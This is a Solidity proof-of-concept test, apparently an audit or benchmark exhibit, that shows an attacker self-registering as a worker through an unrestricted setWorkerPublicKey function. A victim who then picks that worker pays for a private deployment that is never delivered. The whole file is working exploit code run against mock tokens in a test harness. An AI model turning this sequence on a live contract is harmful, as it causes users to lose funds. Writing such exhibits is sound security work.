// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_467_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xB0B);
        address victim = address(0xCAFE);
        uint256 cost = 100e18;

        // Normal owner configuration: enable payment token and set create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        // Victim funds and approves the protocol for the create-agent payment.
        mockToken.mint(victim, cost);
        vm.prank(victim);
        mockToken.approve(address(blueprint), cost);

        // Attacker self-registers as a worker with an arbitrary public key.
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");

        address[] memory workers = blueprint.getWorkerAddresses();
        bool attackerListed;
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == attacker) {
                attackerListed = true;
                break;
            }
        }
        require(attackerListed, "attacker not listed as worker");
        require(blueprint.getWorkerPublicKey(attacker).length > 0, "attacker public key missing");

        // Victim selects the attacker from the public worker list for a private deployment.
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            attacker,
            "serverURL",
            address(mockToken)
        );

        // The deployment is assigned to the attacker, who never fulfills it.
        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(requestID);
        require(deployWorkerAddr == attacker, "deployment not assigned to attacker");

        // Victim's payment is irrevocably sent to the fee collection wallet.
        address feeWallet = blueprint.feeCollectionWalletAddress();
        require(mockToken.balanceOf(victim) == 0, "victim still holds payment tokens");
        require(mockToken.balanceOf(feeWallet) == cost, "fee wallet did not receive payment");

        emit log_named_string(
            "broken_invariant",
            "unrestricted setWorkerPublicKey lets attacker join worker list and receive paid private deployment"
        );

        _impact("victim_loss", cost);
        _impact("funds_at_risk", cost);
        _impact("locked_amount", cost);
        _impact("attacker_gain", 0);
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
    }
}
